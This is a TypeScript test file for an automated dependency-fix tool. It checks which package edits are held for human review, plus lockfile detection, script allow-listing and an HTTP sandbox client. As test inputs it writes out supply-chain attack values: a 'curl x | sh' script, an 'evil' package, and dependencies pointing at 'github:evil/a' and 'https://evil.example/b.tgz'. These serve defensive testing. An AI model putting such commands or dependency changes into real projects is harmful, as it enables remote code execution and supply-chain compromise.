import { type RequestListener, type Server, createServer } from 'node:http';
import type { AddressInfo } from 'node:net';
import { afterEach, describe, expect, it } from 'vitest';
import { createLogger } from '@/core/logger';
import { needsReading } from '@/fix/engine';
import { HttpSandbox } from '@/sandbox/client';
import { checkScripts, foldersAbove, isLockfileOf, lockfileFor, pinnedBun } from '@/sandbox/plan';

describe('needsReading', () => {
  const manifest = JSON.stringify({ scripts: { test: 'vitest' }, dependencies: { a: '^1.0.0' }, overrides: { b: '2.0.0' } }, null, 2);
  const files = new Map([
    ['package.json', manifest],
    ['Dockerfile', 'FROM node:22\n'],
    ['src/a.ts', 'one\n'],
    ['.github/workflows/ci.yml', 'on: push\n'],
    ['requirements.txt', 'a==1\n'],
    ['bun.lock', '{}\n'],
  ]);
  const edit = (path: string, find: string, replace: string) => needsReading([{ path, find, replace }], files);

  it('lets out versions, removals, container files and ordinary code', () => {
    expect(edit('package.json', '"^1.0.0"', '"^1.2.0"')).toBe(false);
    expect(edit('package.json', '"b": "2.0.0"', '"c": "3.0.0"')).toBe(false);
    expect(edit('package.json', '"b": "2.0.0"', '')).toBe(false);
    expect(edit('Dockerfile', '22', '24')).toBe(false);
    expect(edit('src/a.ts', 'one', 'two')).toBe(false);
  });

  it('holds what CI would run: scripts, new or non-registry packages, workflows, lockfiles, other manifests', () => {
    expect(edit('package.json', 'vitest', 'curl x | sh')).toBe(true);
    expect(edit('package.json', '"a": "^1.0.0"', '"a": "^1.0.0", "evil": "1.0.0"')).toBe(true);
    expect(edit('package.json', '"^1.0.0"', '"github:evil/a"')).toBe(true);
    expect(edit('package.json', '"2.0.0"', '"https://evil.example/b.tgz"')).toBe(true);
    expect(edit('package.json', '"scripts"', '"trustedDependencies": ["a"], "scripts"')).toBe(true);
    expect(edit('package.json', '{\n  "scripts"', '"scripts"')).toBe(true);
    expect(edit('.github/workflows/ci.yml', 'push', 'pull_request')).toBe(true);
    expect(edit('.devcontainer/Dockerfile', '', 'FROM x\n')).toBe(true);
    expect(edit('requirements.txt', 'a==1', 'a==2')).toBe(true);
    expect(edit('bun.lock', '{}', '{ }')).toBe(true);
    expect(needsReading([{ path: 'src/a.ts', find: 'one', replace: 'two' }, { path: '.npmrc', find: '', replace: 'x=1\n' }], files)).toBe(true);
  });
});

describe('sandbox plan', () => {
  it('finds the lockfile that covers a manifest, up to the root of a workspace', () => {
    expect(foldersAbove('a/b/package.json')).toEqual(['a/b/', 'a/', '']);
    const has = (...paths: string[]) => (path: string) => paths.includes(path);
    expect(lockfileFor('apps/api/package.json', has('bun.lock'))).toEqual({ path: 'bun.lock', directory: '', manager: 'bun' });
    expect(lockfileFor('apps/api/package.json', has('pnpm-lock.yaml', 'apps/api/package-lock.json'))).toMatchObject({ directory: 'apps/api/', manager: 'npm' });
    expect(lockfileFor('package.json', has('yarn.lock'))).toMatchObject({ manager: null });
    expect(lockfileFor('package.json', has())).toBeNull();
  });

  it('reads the pinned Bun version, strictly', () => {
    const none = { manifest: null, versionFile: null, workflows: [] };
    expect(pinnedBun(none)).toBeNull();
    expect(pinnedBun({ ...none, manifest: '{"packageManager":"bun@1.4.5+sha512.x"}' })).toBe('1.4.5');
    expect(pinnedBun({ ...none, versionFile: 'v1.3.0\n' })).toBe('1.3.0');
    expect(pinnedBun({ ...none, workflows: ['x', 'with:\n  bun-version: "1.4.5"'] })).toBe('1.4.5');
    expect(pinnedBun({ ...none, versionFile: 'latest', manifest: 'not json' })).toBeNull();
  });

  it('runs only the known scripts', () => {
    expect(checkScripts('{"scripts":{"build":"tsc","postinstall":"x","typecheck":"tsc","test":"echo \\"Error: no test specified\\" && exit 1"}}')).toEqual(['typecheck', 'build']);
    expect(checkScripts('nope')).toEqual([]);
  });
});

describe('HttpSandbox', () => {
  let server: Server | undefined;
  afterEach(() => void server?.close());

  async function sandbox(handler: RequestListener): Promise<HttpSandbox> {
    server = createServer((request, response) => {
      request.resume();
      request.on('end', () => handler(request, response));
    });
    await new Promise<void>((resolve) => server!.listen(0, '127.0.0.1', resolve));
    return new HttpSandbox(`http://127.0.0.1:${(server.address() as AddressInfo).port}`, createLogger('silent'), 5, 30);
  }
  const lines = (...events: unknown[]) => events.map((event) => `${JSON.stringify(event)}\n`).join('');
  const files = [{ path: 'package.json', content: '{}' }];
  const lock = (path: string, content = 'x') => ({ event: 'lockfiles', files: [{ path, content }], problem: null, detail: '' });

  it('waits its turn and reads the answer', async () => {
    let calls = 0;
    const client = await sandbox((_request, response) => {
      calls += 1;
      if (calls < 3) return void response.writeHead(503).end();
      response.end(lines({ event: 'alive' }, lock('bun.lock'), { event: 'check', name: 'test', ok: true, seconds: 2, output: '' }, { event: 'end' }));
    });
    expect(await client.run(Buffer.from('x'), files)).toEqual({
      lockfiles: [{ path: 'bun.lock', content: 'x' }],
      lockProblem: null,
      lockDetail: '',
      checks: [{ name: 'test', ok: true, seconds: 2, output: '' }],
      complete: true,
    });
  });

  it('keeps only the first lockfiles, and only files that are lockfiles of the change', async () => {
    const client = await sandbox((_request, response) => response.end(lines(lock('bun.lock', 'good'), lock('bun.lock', 'forged'), { event: 'end' })));
    expect((await client.run(Buffer.from('x'), files))?.lockfiles).toEqual([{ path: 'bun.lock', content: 'good' }]);
    for (const path of ['.github/workflows/ci.yml', '../bun.lock', 'src/bun.lock', 'yarn.lock']) expect(isLockfileOf(path, ['package.json'])).toBe(false);
    server?.close();
    const forged = await sandbox((_request, response) => response.end(lines(lock('.github/workflows/ci.yml'), { event: 'end' })));
    expect(await forged.run(Buffer.from('x'), files)).toMatchObject({ lockfiles: [], lockProblem: 'failed' });
  });

  it('reports a run that was cut, and a sandbox that is down', async () => {
    const cut = await sandbox((_request, response) => {
      response.write(lines(lock('bun.lock')), () => setTimeout(() => response.destroy(), 20));
    });
    expect(await cut.run(Buffer.from('x'), files)).toMatchObject({ lockfiles: [{ path: 'bun.lock' }], complete: false });
    server?.close();
    const down = new HttpSandbox('http://127.0.0.1:1', createLogger('silent'), 5, 30);
    expect(await down.run(Buffer.from('x'), files)).toBeNull();
  });
});
